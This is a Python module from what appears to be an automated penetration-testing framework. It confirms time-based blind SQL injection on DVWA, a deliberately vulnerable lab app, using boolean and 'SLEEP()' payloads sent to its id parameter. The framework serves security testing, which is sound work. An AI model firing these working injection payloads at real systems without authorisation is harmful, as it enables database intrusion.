"""Time-based blind SQL injection on DVWA's own SQL Injection page (standalone addition; not
wired into the planner's registry).

A real MySQL/MariaDB `SLEEP()` target, unlike Juice Shop: `sqli_blind.py`'s own docstring
explains why it ships no default timing sampler -- its backend is SQLite via Sequelize, which
has no sleep function at all. DVWA's backend is MariaDB, which does, so this is the first
engine in this codebase with a genuine live sleep payload to sample. Confirmed by hand before
writing this module (logged in, security=low):

    ?id=1' AND SLEEP(3)-- -   -> curl time_total=3.00s
    ?id=1' AND SLEEP(0)-- -   -> curl time_total=0.002s

Same convention as `sqli_blind.py`'s own module docstring states for `TimingOracle` generally:
"the SQLi engine only ever uses this to strengthen a verdict the boolean oracle already
reached" -- timing never carries a verdict alone here either. This module first establishes a
real boolean difference with the SAME non-timing payload pair DVWA's own query logic supports
(`AND 1=1` / `AND 1=2`, confirmed live: the true one still returns the row, the false one
returns nothing), then samples `SLEEP()` only to corroborate, exactly the shape
`sqli_blind.judge_login(timing=...)` already uses for Juice Shop's login. No new paradigm.
"""

from dataclasses import replace

from red.adapters.http import HttpResult, HttpTool
from red.verify.export_gate import keep
from red.verify.oracle import Candidate, Verdict, VerifiedFinding
from red.verify.oracles.boolean_diff import BooleanDiffOracle
from red.verify.oracles.timing import TimingOracle

DVWA_INTERNAL = "http://172.30.0.60"
SQLI_PATH = "/vulnerabilities/sqli/"
TRUE_PAYLOAD = "1' AND 1=1-- -"
FALSE_PAYLOAD = "1' AND 1=2-- -"
SLEEP_PAYLOAD = "1' AND SLEEP({seconds})-- -"
DELAY_SECONDS = 2
SAMPLES = 3


def _request(http: HttpTool, base_url: str, id_value: str) -> HttpResult:
    return http.request("GET", base_url.rstrip("/") + SQLI_PATH, params={"id": id_value, "Submit": "Submit"})


def judge_boolean(true_result: HttpResult, false_result: HttpResult) -> tuple:
    """Pure decision: establishes the field is live at all, same shape as every other boolean
    check in this codebase. A test can drive it with fixed responses, no network."""
    return BooleanDiffOracle(
        true_result, false_result,
        requests=[
            {"method": "GET", "path": SQLI_PATH, "note": f"id={TRUE_PAYLOAD}"},
            {"method": "GET", "path": SQLI_PATH, "note": f"id={FALSE_PAYLOAD}"},
        ],
    ).judge()


def judge_timing(baseline_ms: list[float], injected_ms: list[float], *, delay_ms: float) -> tuple:
    """Pure decision: a test can drive it with fixed sample lists, no real sleeping."""
    return TimingOracle(
        baseline_ms, injected_ms, delay_ms=delay_ms,
        requests=[
            {"method": "GET", "path": SQLI_PATH, "note": f"id={SLEEP_PAYLOAD.format(seconds=0)}"},
            {"method": "GET", "path": SQLI_PATH, "note": f"id={SLEEP_PAYLOAD.format(seconds=DELAY_SECONDS)}"},
        ],
    ).judge()


def _candidate(url: str) -> Candidate:
    return Candidate(
        domain="web_session",
        title="Time-based blind SQL injection in the id parameter",
        cwe_id="CWE-89",
        stride_category="Tampering",
        mitre_technique_id="T1190",
        target=url,
        severity="critical",
    )


def run(
    http: HttpTool, *, base_url: str = DVWA_INTERNAL, delay_seconds: int = DELAY_SECONDS, samples: int = SAMPLES,
) -> VerifiedFinding | None:
    """Live attempt against an already-authenticated session (see `dvwa_auth.py`).

    First checks the plain boolean pair; only if THAT verifies does it spend the real time
    sampling `SLEEP()` (each sample really sleeps `delay_seconds`, so this is slow on purpose --
    `samples` is kept small by default for that reason, same trade-off `TimingOracle`'s own
    `margin` already documents).
    """
    url = base_url.rstrip("/") + SQLI_PATH
    true_result = _request(http, base_url, TRUE_PAYLOAD)
    false_result = _request(http, base_url, FALSE_PAYLOAD)
    boolean_verdict, proof = judge_boolean(true_result, false_result)
    if boolean_verdict is not Verdict.VERIFIED:
        return keep(_candidate(url), boolean_verdict, proof)

    # Timing only ever annotates a verdict the boolean oracle already reached -- same discipline
    # `sqli_blind.judge_login` documents; it can corroborate but never flip VERIFIED to anything
    # else, since a real injection can still show a small timing gap for unrelated reasons
    # (query caching, load), and "timing never carries a verdict alone" cuts both ways.
    baseline_ms = [_request(http, base_url, SLEEP_PAYLOAD.format(seconds=0)).elapsed_ms for _ in range(samples)]
    injected_ms = [
        _request(http, base_url, SLEEP_PAYLOAD.format(seconds=delay_seconds)).elapsed_ms for _ in range(samples)
    ]
    timing_verdict, timing_proof = judge_timing(baseline_ms, injected_ms, delay_ms=delay_seconds * 1000)
    observed = f"{proof.observed}; timing[{timing_verdict.value}]: {timing_proof.observed}"
    return keep(_candidate(url), boolean_verdict, replace(proof, observed=observed))
